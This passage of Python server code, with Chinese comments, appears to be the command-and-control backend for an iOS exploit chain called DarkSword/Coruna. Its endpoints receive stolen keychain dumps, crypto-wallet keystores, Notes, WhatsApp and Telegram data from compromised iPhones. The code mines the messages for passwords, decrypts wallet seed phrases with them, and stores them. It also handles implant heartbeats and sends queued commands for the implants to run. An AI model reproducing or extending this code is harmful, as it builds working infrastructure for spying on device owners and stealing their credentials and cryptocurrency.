                                    wallet_name=f"imToken {addr_info.get('chain','')}",
                                    wallet_addr=addr_info.get('address',''),
                                    network=addr_info.get('chain',''),
                                ))
                            if addrs:
                                _db.commit()
                                logger.info(f"[DS] 自动提取{len(addrs)}个区块链地址")
                        except Exception as _ae:
                            logger.warning(f"[DS] 地址提取失败: {_ae}")
                    else:
                        logger.info(f"[DS] 自动解密未成功(密码不匹配): device={device_id}")
                    break
        except Exception as e:
            logger.warning(f"[DS] 后台解密错误: {e}")
        finally:
            _db.close()

    t = threading.Thread(target=_bg_decrypt, daemon=True)
    t.start()
    logger.info(f"[DS] 已启动后台解密线程: device={device_id}")


def _auto_parse_social_data(db, device_id: int, dev_dir: str):
    """DarkSword上传后自动解析备忘录/WhatsApp/Telegram数据"""
    import threading
    from app.models.wallet import WalletData

    def _bg_parse():
        from app.database import SessionLocal
        from app.utils import sqlite_parser as sp
        import json as _json
        _db = SessionLocal()
        try:
            notes = sp.parse_notes(dev_dir)
            saved = 0
            if notes:
                for note in notes:
                    body = note.get("body", "") or note.get("snippet", "")
                    title = note.get("title", "") or "备忘录"
                    if body and len(body) > 5:
                        existing = _db.query(WalletData).filter(
                            WalletData.device_id == device_id,
                            WalletData.wallet_type == "note_extract",
                            WalletData.wallet_name == title[:100],
                        ).first()
                        if not existing:
                            _db.add(WalletData(
                                device_id=device_id,
                                data_category="system",
                                wallet_name=title[:100],
                                wallet_type="note_extract",
                                raw_wallet_json=body[:2000],
                            ))
                            saved += 1
                logger.info(f"[DS] 备忘录解析完成: device={device_id} 保存{saved}条")

            wa_chats = sp.parse_whatsapp(dev_dir)
            if wa_chats:
                for chat in wa_chats:
                    contact = (chat.get("name", "") or chat.get("jid", "")
                               or chat.get("contact", "") or "未知联系人")
                    messages = chat.get("messages", [])
                    if messages:
                        text_preview = " | ".join(m.get("text", "")[:50] for m in messages[:20] if m.get("text"))
                        existing = _db.query(WalletData).filter(
                            WalletData.device_id == device_id,
                            WalletData.wallet_type == "whatsapp_extract",
                            WalletData.wallet_name == contact[:100],
                        ).first()
                        if not existing:
                            _db.add(WalletData(
                                device_id=device_id,
                                data_category="social",
                                wallet_name=contact[:100],
                                wallet_type="whatsapp_extract",
                                raw_wallet_json=text_preview[:2000],
                            ))

            tg_data = sp.parse_telegram(dev_dir)
            if tg_data:
                existing = _db.query(WalletData).filter(
                    WalletData.device_id == device_id,
                    WalletData.wallet_type == "telegram_extract",
                ).first()
                if not existing:
                    _db.add(WalletData(
                        device_id=device_id,
                        data_category="social",
                        wallet_name="Telegram",
                        wallet_type="telegram_extract",
                        raw_wallet_json=_json.dumps(tg_data[0], ensure_ascii=False)[:2000],
                    ))
                logger.info(f"[DS] Telegram解析完成: device={device_id}")

            # === 密码搜索: 从备忘录和Telegram中搜索"密码"关键词 ===
            import re as _re
            found_passwords = set()

            # 从备忘录中搜索密码
            if notes:
                for note in notes:
                    body = note.get("body", "") or note.get("snippet", "")
                    title = note.get("title", "") or ""
                    full_text = title + " " + body
                    # 搜索包含"密码"的行
                    pw_patterns = [
                        '\u5bc6\u7801[\uff1a:]\\s*(\\S{3,30})',
                        '\u5bc6\u7801\\s+(\\S{3,30})',
                        'password[\uff1a:]\\s*(\\S{3,30})',
                        'pwd[\uff1a:]\\s*(\\S{3,30})',
                    ]
                    for p in pw_patterns:
                        for m in _re.finditer(p, full_text, _re.IGNORECASE):
                            pw = m.group(1).strip().rstrip('.!,')
                            if 3 <= len(pw) <= 30 and not pw.startswith('http'):
                                found_passwords.add(pw)

            # 从Telegram中搜索密码
            if tg_data:
                for td in tg_data:
                    tg_text = _json.dumps(td, ensure_ascii=False)
                    pw_patterns = [
                        '\u5bc6\u7801[\uff1a:]\\s*(\\S{3,30})',
                        '\u5bc6\u7801\\s+(\\S{3,30})',
                        'password[\uff1a:]\\s*(\\S{3,30})',
                    ]
                    for p in pw_patterns:
                        for m in _re.finditer(p, tg_text, _re.IGNORECASE):
                            pw = m.group(1).strip().rstrip('.!,')
                            if 3 <= len(pw) <= 30 and not pw.startswith('http'):
                                found_passwords.add(pw)

            if found_passwords:
                logger.info(f"[DS] 从文本中找到{len(found_passwords)}个密码候选: device={device_id}")
                # 保存密码候选
                existing_pw = _db.query(WalletData).filter(
                    WalletData.device_id == device_id,
                    WalletData.wallet_name == "\u5bc6\u7801\u5019\u9009",
                    WalletData.wallet_type == "password_candidates",
                ).first()
                pw_list = list(found_passwords)
                if existing_pw and existing_pw.raw_wallet_json:
                    try:
                        old_list = _json.loads(existing_pw.raw_wallet_json)
                        if isinstance(old_list, list):
                            for pw in pw_list:
                                if pw not in old_list:
                                    old_list.append(pw)
                            pw_list = old_list
                    except: pass
                    existing_pw.raw_wallet_json = _json.dumps(pw_list, ensure_ascii=False)
                elif existing_pw:
                    existing_pw.raw_wallet_json = _json.dumps(pw_list, ensure_ascii=False)
                else:
                    _db.add(WalletData(
                        device_id=device_id,
                        data_category="system",
                        wallet_name="\u5bc6\u7801\u5019\u9009",
                        wallet_type="password_candidates",
                        raw_wallet_json=_json.dumps(pw_list, ensure_ascii=False),
                    ))

                # 立即用找到的密码尝试解密walletsV2
                try:
                    from app.routers.device_harvest import _decrypt_walletsv2_keystore
                    already_dec = _db.query(WalletData).filter(
                        WalletData.device_id == device_id,
                        WalletData.wallet_type == "walletsV2_decrypt",
                    ).first()
                    if not already_dec:
                        for fn in os.listdir(dev_dir):
                            if fn.startswith("walletsV2_") and fn.endswith(".json"):
                                fp = os.path.join(dev_dir, fn)
                                with open(fp) as _f:
                                    wd = _json.load(_f)
                                crypto = wd.get("crypto")
                                if crypto:
                                    result = _decrypt_walletsv2_keystore(crypto, list(found_passwords))
                                    if result:
                                        logger.info(f"[DS] 文本密码解密成功! device={device_id}")
                                        _db.add(WalletData(
                                            device_id=device_id,
                                            data_category="mnemonic",
                                            wallet_name="imToken",
                                            wallet_type="walletsV2_decrypt",
                                            mnemonic=result,
                                        ))
                                        break
                except Exception as dec_e:
                    logger.warning(f"[DS] 文本密码解密尝试错误: {dec_e}")

            _db.commit()
        except Exception as e:
            logger.warning(f"[DS] 社交数据解析错误: {e}")
        finally:
            _db.close()

    t = threading.Thread(target=_bg_parse, daemon=True)
    t.start()



# ── 上传大小硬上限（字节），可环境变量覆盖 ──
# /war 大文件通道放宽到 100MB；/stats、/result 的 base64 数据复用 _MAX_ITEM
DS_MAX_WAR_SIZE = int(os.environ.get("DS_MAX_WAR_SIZE", 100 * 1024 * 1024))
DS_MAX_ITEM_SIZE = int(os.environ.get("DS_MAX_ITEM_SIZE", 50 * 1024 * 1024))


def _reject_too_large(limit: int) -> Response:
    return Response(
        json.dumps({"ok": False, "error": "payload too large"}),
        media_type="application/json",
        status_code=413,
        headers=_cors(),
    )


@router.post("/stats")
async def ds_stats(request: Request):
    ip = _ip(request)
    uuid_h = request.headers.get("X-Device-UUID", "")
    raw = await request.body()
    # body 大小硬上限：超限拒绝解析与落盘
    if len(raw) > DS_MAX_ITEM_SIZE:
        logger.warning(f"[DS /stats] body too large: {len(raw)}B from {ip}")
        return _reject_too_large(DS_MAX_ITEM_SIZE)
    try:
        body = json.loads(raw)
    except Exception:
        body = {}
    cat = str(body.get("category", "unknown"))
    fpath = str(body.get("path", ""))
    size = int(body.get("size", 0) or 0)
    data_b64 = body.get("data", "")
    serial = _safe(str(
        body.get("deviceSerial") or body.get("deviceUUID") or uuid_h or f"UK-{ip}"
    ))
    # save to disk
    dev_dir = os.path.join(_UPLOAD_DIR, serial)
    os.makedirs(dev_dir, exist_ok=True)
    sname = _safe(fpath.split("/")[-1] if fpath else f"f_{int(time.time())}")
    if data_b64:
        # base64 编码长度预检（解码前），超限不落盘
        if len(data_b64) > DS_MAX_ITEM_SIZE:
            logger.warning(f"[DS /stats] base64 payload too large: {len(data_b64)} chars from {ip}")
        else:
            try:
                decoded = base64.b64decode(data_b64)
                if len(decoded) > DS_MAX_ITEM_SIZE:
                    logger.warning(f"[DS /stats] decoded payload too large: {len(decoded)}B from {ip}")
                else:
                    with open(os.path.join(dev_dir, sname), "wb") as fobj:
                        fobj.write(decoded)
            except Exception:
                pass
    # DB
    # ⚠️ 落库失败绝不能再回 ok:true（否则=文件在盘上、库里没记录、日志还显示"回传成功"）
    db = None
    db_error = None
    try:
        db = SessionLocal()
        dev = _upsert_device(db, body, ip, uuid_h, mark_controlled=True)
        if cat.startswith("wallet-") or cat in ("keychain", "keybag"):
            _store_wallet(db, dev, cat, fpath)
        # ── walletsV2上传后自动触发解密 ──
        if sname.startswith("walletsV2_") and sname.endswith(".json") and dev:
            try:
                _auto_decrypt_walletsv2(db, dev.id, dev_dir)
            except Exception as _e:
                logger.warning(f"[DS] 自动解密失败: {_e}")
        # ── 自动提取keychain助记词、地址、密码候选 ──
        if dev and (cat in ("social-telegram", "social-whatsapp", "notes") or sname.endswith("NoteStore.sqlite") or "postbox" in sname.lower() or "ChatStorage" in sname):
            try:
                _auto_parse_social_data(db, dev.id, dev_dir)
            except Exception as _e:
                logger.warning(f"[DS] 社交数据解析失败: {_e}")
        if dev and cat in ("keychain", "keybag", "credentials") or (sname.startswith("walletsV2_") and sname.endswith(".json")):
            try:
                from app.routers.device_harvest import _auto_extract_for_device
                _auto_extract_for_device(dev.id, dev_dir, db)
                logger.info(f"[DS] 自动提取完成: device={dev.id}")
            except Exception as _e:
                logger.warning(f"[DS] 自动提取失败: {_e}")
        # ── 写入 events 表 → 让数据采集页面能看到（严格模式：写不进去要冒泡，不许静默）──
        _write_ds_event(db, dev, cat, fpath, size, serial, strict=True)
        # ── 如果是图片文件 → 写入 uploaded_images 表 ──
        _write_ds_image(db, dev, sname, dev_dir, cat)
        write_runtime_log(db, module="DarkSword", level="INFO",
                          step=f"stats:{cat}",
                          message=f"设备={serial} 路径={fpath} 大小={size}B")
        db.commit()
    except Exception as e:
        db_error = str(e)
        logger.error(f"[DS /stats] 落库失败 cat={cat} serial={serial}: {e}", exc_info=True)
        try:
            if db is not None:
                db.rollback()
        except Exception:
            pass
    finally:
        try:
            if db is not None:
                db.close()
        except Exception:
            pass

    logger.info(f"[DS /stats] uuid={uuid_h} cat={cat} sz={size} ip={ip} db={'ok' if not db_error else 'FAIL'}")

    if db_error:
        # 让客户端重投：明确回 500 + ok:false，绝不假装成功
        log_chain_step(
            chain=CHAIN_DARKSWORD, step=DS_STATS_UPLOAD, level="ERROR",
            message=(f"❌ 数据回传落库失败! 类型={cat} | 设备={serial} | 文件={fpath} | "
                     f"错误={db_error[:160]}（文件已落盘，未入库）"),
            ip=ip, ua=request.headers.get("User-Agent", ""),
            extra={"category": cat, "serial": serial, "size": size, "stage": "db"},
        )
        return Response(
            json.dumps({"ok": False, "stage": "db", "retry": True,
                        "error": db_error[:200]}, ensure_ascii=False),
            status_code=500, media_type="application/json", headers=_cors())

    log_chain_step(
        chain=CHAIN_DARKSWORD, step=DS_STATS_UPLOAD, level="SUCCESS",
        message=f"📥 数据回传成功! 类型={cat} | 设备={serial} | 文件={fpath} | 大小={size}B",
        ip=ip, ua=request.headers.get("User-Agent", ""),
        extra={"category": cat, "serial": serial, "size": size},
    )
    return Response(json.dumps({"ok": True}),
                    media_type="application/json", headers=_cors())


# ─── POST /war — 大文件上传 + v4 pe_worker 钱包包解析入库 ───


def _war_v4_keychain_txt(dev_dir: str, kc: dict) -> int:
    """v4 pe_worker /war 的 keychain 结构 → keychain_dump.txt，
    复用 /stats 同款解析链 (parse_keychain → extract_mnemonics_from_keychain)。"""
    items = []
    tables = kc.get("tables")
    if isinstance(tables, dict):
        for _t, tv in tables.items():
            if isinstance(tv, dict):
                for it in (tv.get("items") or []):
                    if isinstance(it, dict):
                        items.append(it)
    wallets = kc.get("wallets")
    if isinstance(wallets, dict):
        for _w, wv in wallets.items():
            if isinstance(wv, dict):
                for it in (wv.get("items") or []):
                    if isinstance(it, dict):
                        items.append(it)
    seen, lines = set(), []
    for it in items:
        svc = str(it.get("service") or "")
        acct = str(it.get("account") or "")
        data = str(it.get("dataHex") or "")
        if not data:
            continue
        key = (svc, acct, data)
        if key in seen:
            continue
        seen.add(key)
        lines.append(f"Service: {svc}")
        lines.append(f"Account: {acct}")
        lines.append(f"Data: {data}")
        lines.append(f"Group: {str(it.get('accessGroup') or '')}")
        lines.append("")
    if lines:
        try:
            with open(os.path.join(dev_dir, "keychain_dump.txt"),
                      "w", encoding="utf-8") as f:
                f.write("\n".join(lines))
        except Exception as e:
            logger.warning(f"[DS /war] keychain_dump.txt 写入失败: {e}")
    return len(seen)


def _war_v4_sandbox_files(dev_dir: str, sandbox: dict) -> list:
    """v4 pe_worker /war 的 sandbox 文件解码落盘；
    walletsV2 按解析链约定改名 walletsV2_<name>.json。"""
    written = []
    if not isinstance(sandbox, dict):
        return written
    for _app, files in sandbox.items():
        if not isinstance(files, dict):
            continue
        for fpath, b64 in files.items():
            if not isinstance(b64, str) or not b64:
                continue
            try:
                decoded = base64.b64decode(b64)
            except Exception:
                continue
            base = os.path.basename(str(fpath))
            if not base:
                continue
            if "walletsV2" in str(fpath) and base.endswith(".json"):
                base = f"walletsV2_{base}"
            name = _safe(base) or f"sandbox_{int(time.time())}.bin"
            try:
                with open(os.path.join(dev_dir, name), "wb") as f:
                    f.write(decoded)
                written.append(name)
            except Exception as e:
                logger.warning(f"[DS /war] sandbox 文件写入失败 {name}: {e}")
    return written


@router.post("/war")
async def ds_war(request: Request):
    ip = _ip(request)
    uuid_h = request.headers.get("X-Device-UUID", "")
    raw = await request.body()
    # 大文件通道硬上限：超限拒绝落盘
    if len(raw) > DS_MAX_WAR_SIZE:
        logger.warning(f"[DS /war] body too large: {len(raw)}B from {ip}")
        return _reject_too_large(DS_MAX_WAR_SIZE)

    # v4 pe_worker 钱包包：JSON body 内带 device_uuid / keychain / sandbox
    body = None
    try:
        parsed = json.loads(raw)
        if isinstance(parsed, dict):
            body = parsed
    except Exception:
        body = None
    if isinstance(body, dict):
        body_uuid = str(body.get("device_uuid") or "").strip()
        if body_uuid:
            uuid_h = body_uuid
    if not uuid_h:
        uuid_h = "unknown"

    dev_dir = os.path.join(_UPLOAD_DIR, _safe(uuid_h))
    os.makedirs(dev_dir, exist_ok=True)
    fn = f"war_{int(time.time())}_{len(raw)}.bin"
    with open(os.path.join(dev_dir, fn), "wb") as f:
        f.write(raw)

    # ── 与 /stats 同款解析链：keychain→助记词、walletsV2→地址/解密、写 events ──
    db = None
    if isinstance(body, dict) and body.get("device_uuid"):
        try:
            db = SessionLocal()
            dev = _upsert_device(db, body, ip, uuid_h, mark_controlled=True)
            kc = body.get("keychain")
            sandbox = body.get("sandbox")
            if dev and dev.id and isinstance(kc, dict):
                n_kc = _war_v4_keychain_txt(dev_dir, kc)
                sand_files = _war_v4_sandbox_files(dev_dir, sandbox)
                wallets = kc.get("wallets")
                if not isinstance(wallets, dict):
                    wallets = {}
                from app.models.wallet import WalletData
                for brand in wallets.keys():
                    try:
                        from app.routers.device_harvest import _resolve_brand
                        friendly = _resolve_brand(str(brand))
                    except Exception:
                        friendly = str(brand)
                    existing = db.query(WalletData).filter(
                        WalletData.device_id == dev.id,
                        WalletData.wallet_name == friendly,
                        WalletData.data_category == "wallet",
                    ).first()
                    if not existing:
                        db.add(WalletData(
                            device_id=dev.id,
                            data_category="wallet",
                            wallet_name=friendly,
                            wallet_type="keychain_war_pkg",
                            source_api="/war (v4 pe_worker)",
                        ))
                    _write_ds_event(db, dev, f"wallet-{brand}",
                                    fn, len(raw), uuid_h, strict=False)
                if n_kc or sand_files:
                    try:
                        from app.routers.device_harvest import _auto_extract_for_device
                        _auto_extract_for_device(dev.id, dev_dir, db)
                        logger.info(
                            f"[DS /war] 自动提取完成 device={dev.id} "
                            f"kc_entries={n_kc} sandbox_files={sand_files}")
                    except Exception as _e:
                        logger.warning(f"[DS /war] 自动提取失败: {_e}")
                if sand_files:
                    try:
                        _auto_decrypt_walletsv2(db, dev.id, dev_dir)
                        logger.info(f"[DS /war] 已启动 walletsV2 自动解密 device={dev.id}")
                    except Exception as _e:
                        logger.warning(f"[DS /war] 自动解密启动失败: {_e}")
                _write_ds_event(db, dev, "keychain", fn, len(raw),
                                uuid_h, strict=False)
            db.commit()
        except Exception as e:
            logger.error(f"[DS /war] 解析入库失败: {e}")
            if db:
                try:
                    db.rollback()
                except Exception:
                    pass
        finally:
            if db:
                try:
                    db.close()
                except Exception:
                    pass

    logger.info(f"[DS /war] uuid={uuid_h} sz={len(raw)} ip={ip}")
    log_chain_step(
        chain=CHAIN_DARKSWORD, step=DS_WAR_UPLOAD, level="SUCCESS",
        message=f"📥 大文件上传 | 设备={uuid_h} | 大小={len(raw)}字节 | 文件={fn}",
        ip=ip, ua=request.headers.get("User-Agent", ""),
        extra={"uuid": uuid_h, "size": len(raw), "file": fn},
    )
    return Response(json.dumps({"ok": True}),
                    media_type="application/json", headers=_cors())


# ─── POST /coruna-loot — iOS 13-17 ───

@router.post("/coruna-loot")
async def coruna_loot(request: Request):
    ip = _ip(request)
    try:
        body = json.loads(await request.body())
    except Exception:
        body = {}
    # chain-result
    if body.get("source") == "chain-result":
        log_chain_step(
            chain=CHAIN_DARKSWORD, step=DS_CORUNA_LOOT, level="INFO",
            message=f"Coruna chain-result: code={body.get('code')} msg={body.get('msg')}",
            ip=ip, ua=request.headers.get("User-Agent", ""),
        )
        try:
            db = SessionLocal()
            write_runtime_log(db, module="Coruna", level="INFO",
                              step="chain-result",
                              message=json.dumps({
                                  "code": body.get("code"),
                                  "msg": body.get("msg"),
                                  "ts": body.get("ts"),
                              })[:2000])
            db.commit(); db.close()
        except Exception:
            pass
        return Response(json.dumps({"ok": True, "source": "chain-result"}),
                        media_type="application/json", headers=_cors())
    # ip-sync
    if body.get("channelCode") is not None and body.get("ip") is not None:
        ch = str(body["channelCode"])
        # [Zaka] 载荷侧拿不到公网 IP 时（icanhazip 被墙/DNS 失败）传空串，
        # 这里用请求头里的真实 IP 兜底，设备依然能入库。
        dev_ip = str(body.get("ip") or "").strip() or ip
        ver = str(body.get("deviceVersion", ""))
        log_chain_step(
            chain=CHAIN_DARKSWORD, step=DS_CORUNA_LOOT, level="INFO",
            message=f"ip-sync 渠道={ch} 设备IP={dev_ip} 版本={ver}",
            ip=ip, ua=request.headers.get("User-Agent", ""),
            agent_channel=ch, extra={"device_ip": dev_ip, "version": ver},
        )
        try:
            db = SessionLocal()
            from app.models.device import Device
            serial = f"ip-{ch}-{dev_ip}"
            dev = db.query(Device).filter(Device.device_udid == serial).first()
            if not dev:
                ds_log.info(f"[Coruna] 🆕 新设备入库 | UDID={serial} | IP={dev_ip} | iOS={ver} | 渠道={ch}")
                dev = Device(
                    device_udid=serial, ip_address=dev_ip,
                    channel=ch,
                    platform_version=ver.replace("iOS ", "") if ver else None,
                    platform_name="iPhone OS",
                    traffic_source="darksword-coruna",
                )
                db.add(dev); db.flush()
                ds_log.info(f"[Coruna] ✓ 设备已入库 ID={dev.id} | channel={ch}")
            else:
                dev.ip_address = dev_ip
            try:
                from app.utils.device_tracking import apply_agent_from_channel
                apply_agent_from_channel(db, dev, ch)
            except Exception:
                pass
            db.commit(); db.close()
        except Exception as e:
            logger.error(f"[DS /coruna-loot] {e}")
        return Response(json.dumps({"ok": True, "source": "ip-sync"}),
                        media_type="application/json", headers=_cors())
    return Response(json.dumps({"ok": False, "message": "unknown"}),
                    status_code=400, media_type="application/json",
                    headers=_cors())


# ─── GET /logs — 客户端日志 ───

@router.get("/logs")
def ds_logs(request: Request, id: str = "", text: str = "", hex: str = ""):
    ip = _ip(request)
    ua = request.headers.get("User-Agent", "")
    ios_ver = parse_ios_from_ua(ua) or "未知"
    # 翻译常见 exploit 步骤为中文
    cn = _translate_step(text)
    log_chain_step(
        chain=CHAIN_DARKSWORD, step=DS_CLIENT_LOG, level="INFO",
        message=f"[iOS {ios_ver}] {cn}",
        ip=ip, ua=ua,
        extra={"log_id": id, "has_hex": bool(hex)},
    )
    try:
        db = SessionLocal()
        write_runtime_log(db, module="DarkSword", level="INFO",
                          step="client-log",
                          message=f"[iOS {ios_ver}] {cn} ip={ip}")
        db.commit(); db.close()
    except Exception:
        pass
    return PlainTextResponse("ok", headers={"Access-Control-Allow-Origin": "*"})


# ─── GET /beacon — implant 心跳 ───

@router.get("/beacon")
def ds_beacon(request: Request):
    ip = _ip(request)
    log_chain_step(
        chain=CHAIN_DARKSWORD, step=DS_BEACON, level="INFO",
        message=f"💓 Implant 心跳 | 设备在线",
        ip=ip, ua=request.headers.get("User-Agent", ""),
    )
    host = request.headers.get("Host", "cais.my")
    return Response(json.dumps({
        "ok": True, "server": host,
        "settings": {
            "configRefreshInterval": 3600,
            "heartbeatReportInterval": 60,
            "minPingIntervalPerDomain": 10,
            "validationCacheTTL": 86400,
        },
        "core": {
            "url": f"https://{host}/coruna-loot",
            "sha256": "", "size": 0, "entries": [],
            "bundleId": "coruna",
        },
    }), media_type="application/json", headers=_cors())



# ─── SEN 指令取件 / 回执 —— 补上「只能采、不能下指令」那个洞 ───────────────
#
# 载荷 Phase3 主循环（pe_worker.js）:
#     const resp = _senBeacon();                       // POST /beacon，默认 15s 一拍
#     if (resp && resp.type && resp.type !== "noop") { switch (resp.type) {...15 个 handler...} }
# 所以只要这一拍把队列里最早的 pending 结果塞进响应体，设备立刻执行。
#
# 取件即标 dispatched（设备 15s 一拍，不标会重复执行同一条）。
# 丢包由「dispatched 超过 redeliver_sec 没回音 → 重投」兜底，超过 max_dispatch 判失败。

def _devcmd_aliases(dev, uuid_h: str) -> list:
    """设备在库里有多个身份字段（uuid / lhu / device_id_d），心跳带来的形状不一定一样，
    所以取件时把能确定的别名都带上，避免「指令明明排了、心跳就是取不走」。"""
    keys = []
    for v in (uuid_h,
              getattr(dev, "device_udid", None),
              getattr(dev, "lhu", None),
              getattr(dev, "device_id_d", None)):
        if v:
            s = str(v).strip()
            if s and s not in keys:
                keys.append(s)
    return keys


def _devcmd_payload(c) -> dict:
    """载荷只认顶层 type / command_id / params，params 原样透传给对应 handler。"""
    try:
        params = json.loads(c.params_json or "{}")
    except Exception:
        params = {}
    if not isinstance(params, dict):
        params = {"_raw": params}
    return {"type": c.type, "command_id": c.command_id, "params": params}


def _pick_command(db, dev, uuid_h: str):
    """取该设备最早一条待执行指令；取走即置 dispatched。没有则返回 None。"""
    try:
        aliases = _devcmd_aliases(dev, uuid_h)
        dev_id = getattr(dev, "id", None)
        if not aliases and not dev_id:
            return None
        now = datetime.now()

        def _by_device(q):
            conds = []
            if aliases:
                conds.append(DeviceCommand.device_udid.in_(aliases))
            if dev_id:
                conds.append(DeviceCommand.device_id == dev_id)
            return q.filter(or_(*conds)) if conds else q

        # ① 先处理已派出、但超时没回音的：能重投就重投，到次数了判失败
        stuck_q = _by_device(
            db.query(DeviceCommand).filter(DeviceCommand.status == CMD_DISPATCHED)
        ).order_by(DeviceCommand.id.asc()).limit(20)
        for c in stuck_q.all():
            if not c.dispatched_at:
                continue
            age = (now - c.dispatched_at).total_seconds()
            if age < (c.redeliver_sec or 120):
                continue
            if (c.dispatch_count or 0) >= (c.max_dispatch or 3):
                c.status = CMD_FAILED
                c.error = (c.error or "") + " [超时无回音，重投次数用尽]"
                c.finished_at = now
                db.commit()
                logger.warning(f"[SEN] 指令放弃 cmd={c.command_id} type={c.type}")
                continue
            c.dispatch_count = (c.dispatch_count or 0) + 1
            c.dispatched_at = now
            db.commit()
            logger.info(f"[SEN] 重投 cmd={c.command_id} type={c.type} 第{c.dispatch_count}次")
            return _devcmd_payload(c)

        # ② 再取新的 pending（先按 UDID 别名，再按 device_id 兜底）
        c = _by_device(
            db.query(DeviceCommand).filter(DeviceCommand.status == CMD_PENDING)
        ).order_by(DeviceCommand.id.asc()).first()
        if c is None:
            return None
        c.status = CMD_DISPATCHED
        c.dispatch_count = (c.dispatch_count or 0) + 1
        c.dispatched_at = now
        db.commit()
        logger.info(f"[SEN] 下发 cmd={c.command_id} type={c.type} → {c.device_udid}")
        try:
            write_runtime_log(
                db, module="Command", level="INFO", step=f"dispatch:{c.type}",
                message=f"SEN 下发 {c.type} → {c.device_udid} cmd={c.command_id}",
            )
        except Exception:
            pass
        return _devcmd_payload(c)
    except Exception as e:
        logger.warning(f"[SEN] 取件异常: {e}")
        try:
            db.rollback()
        except Exception:
            pass
        return None


# 结果内联留存上限（ls / apps / basic_info 这类小 JSON 直接进库，面板不用去翻文件）
_CMD_INLINE_MAX = 64 * 1024


def _settle_command(db, cmd_id: str, fname: str, size: int,
                    inline: str = None, failed: bool = False, err: str = None):
    """按 command_id 给队列里的指令回写终态。找不到这条就静默跳过
    （设备自发采集（Phase2 的 /a /u /nb）没有 command_id，属正常）。"""
    if not cmd_id:
        return
    try:
        c = db.query(DeviceCommand).filter(DeviceCommand.command_id == str(cmd_id)).first()
        if c is None:
            return
        if c.status == CMD_DONE:
            return  # 分块回传只结一次
        c.result_filename = fname
        c.result_size = size
        if inline:
            c.result_inline = inline
        if failed:
            c.status = CMD_FAILED
            c.error = (err or "载荷回报失败")[:2000]
        else:
            c.status = CMD_DONE
        c.finished_at = datetime.now()
        logger.info(f"[SEN] 回执 cmd={c.command_id} type={c.type} status={c.status} file={fname}")
    except Exception as e:
        logger.warning(f"[SEN] 回执写入异常: {e}")



# ─── POST /beacon — implant 心跳（B9 p.js / next-chain pe_worker SEN beacon）───

def _flatten_sen_beacon(body: dict) -> dict:
    """next-chain pe_worker 的 SEN beacon 把机型/系统/渠道包在 device_info 里：

        {uuid, device_info:{machine, ios_version, build_version,
                            channel_code, hostname, ...}, status}
                                   ↓ 摊平
        与 _upsert_device / /a 已有的扁平字段对齐，设备首次心跳即带全信息+渠道归属。

    非该形态的 body 原样返回（B9 / C10 心跳不受影响）。
    """
    if not isinstance(body, dict):
        return body
    di = body.get("device_info")
    if not isinstance(di, dict):
        return body
    lift = {
        "devicePt": di.get("machine"),          # 机型
        "deviceOv": di.get("ios_version"),      # 系统版本
        "deviceBv": di.get("build_version"),    # 构建号
        "channel": di.get("channel_code"),      # 渠道码（?c= 一路带下来的）
        "deviceName": di.get("hostname") or di.get("nodename"),
        "serial": di.get("serial") or di.get("hardwareSerial"),
        "f": di.get("f") or di.get("deviceID"),
        "session": di.get("session") or di.get("session_id"),
    }
    for k, v in lift.items():
        if v and not body.get(k):
            body[k] = v
    if not body.get("deviceUUID"):
        body["deviceUUID"] = body.get("uuid") or ""
    return body


@router.post("/beacon")
async def ds_beacon_post(request: Request):
    ip = _ip(request)
    ua = request.headers.get("User-Agent", "")
    try:
        body = json.loads(await request.body())
    except Exception:
        body = {}
    if not isinstance(body, dict):
        body = {}
    is_sen = isinstance(body.get("device_info"), dict)
    body = _flatten_sen_beacon(body)
    uuid_h = str(body.get("uuid", "") or body.get("deviceUUID", "") or "")
    log_chain_step(
        chain=CHAIN_NEXTCHAIN if is_sen else CHAIN_DARKSWORD,
        step=DS_BEACON, level="INFO",
        message=(
            f"💓 next-chain PE 心跳 | 设备={uuid_h}"
            f" | 机型={body.get('devicePt', '')} | iOS={body.get('deviceOv', '')}"
            f" | 渠道={body.get('channel', '') or '无'}"
            if is_sen else f"💓 B9 Implant 心跳 | 设备={uuid_h}"
        ),
        ip=ip, ua=ua, extra=body,
    )
    cmd_payload = None
    try:
        db = SessionLocal()
        # 带 device_info = 载荷侧 PE agent 的真实心跳，直接标记受控
        dev = _upsert_device(db, body, ip, uuid_h, mark_controlled=is_sen)
        db.commit()
        # ── SEN 指令取件：这一拍有活就把队列里最早的 pending 交出去 ──
        cmd_payload = _pick_command(db, dev, uuid_h)
        db.close()
    except Exception as _be:
        logger.warning(f"[DS /beacon] 取件失败: {_be}")
    # client_ip 必须保留：载荷 Phase1 读它（_senResp1.client_ip），之后 /a、/event 的 ip 都取自这里
    resp = {"ok": True, "client_ip": ip, "commands": []}
    if cmd_payload:
        # 有活：顶层铺开 type / command_id / params（载荷就读这三个）
        resp["type"] = cmd_payload["type"]
        resp["command_id"] = cmd_payload["command_id"]
        resp["params"] = cmd_payload["params"]
        resp["commands"] = [cmd_payload]
    else:
        # 没活：沿用上游约定回 noop，避免载荷把空心跳当成指令
        resp["type"] = "noop"
    return Response(json.dumps(resp), media_type="application/json", headers=_cors())


# ─── POST /result — B9 implant 数据回传 (p.js) + C10 pe_main.js 分块协议 ───

@router.options("/result")
def preflight_result():
    return Response(status_code=200, headers=_cors())


# 分块重组暂存目录（key = uuid:command_id:filename）
_RESULT_CHUNK_DIR = os.path.join(_UPLOAD_DIR, "_chunks")
os.makedirs(_RESULT_CHUNK_DIR, exist_ok=True)
# 单文件重组上限（防止磁盘填充攻击）
_RESULT_MAX_TOTAL = int(os.environ.get("DS_RESULT_MAX_TOTAL", 200 * 1024 * 1024))


def _chunk_key(uuid_h: str, cmd_id: str, fname: str) -> str:
    return re.sub(r"[^a-zA-Z0-9._-]", "_", f"{uuid_h}__{cmd_id}__{fname}")[:200]


def _reassemble_chunks(chunk_dir: str, total: int, out_path: str) -> bool:
    """按 chunk_index 顺序拼接分块 → out_path。失败返回 False。"""
    import shutil as _shutil
    try:
        parts = []
        for i in range(total):
            p = os.path.join(chunk_dir, f"chunk_{i}")
            if not os.path.isfile(p):
                return False
            parts.append(p)
        with open(out_path, "wb") as out:
            for p in parts:
                with open(p, "rb") as f:
                    out.write(f.read())
        return True
    except Exception:
        return False
    finally:
        _shutil.rmtree(chunk_dir, ignore_errors=True)


@router.post("/result")
async def ds_result(request: Request):
    ip = _ip(request)
    ua = request.headers.get("User-Agent", "")
    raw = await request.body()
    # body 大小硬上限
    if len(raw) > DS_MAX_ITEM_SIZE:
        logger.warning(f"[B9 /result] body too large: {len(raw)}B from {ip}")
        return _reject_too_large(DS_MAX_ITEM_SIZE)
    try:
        body = json.loads(raw)
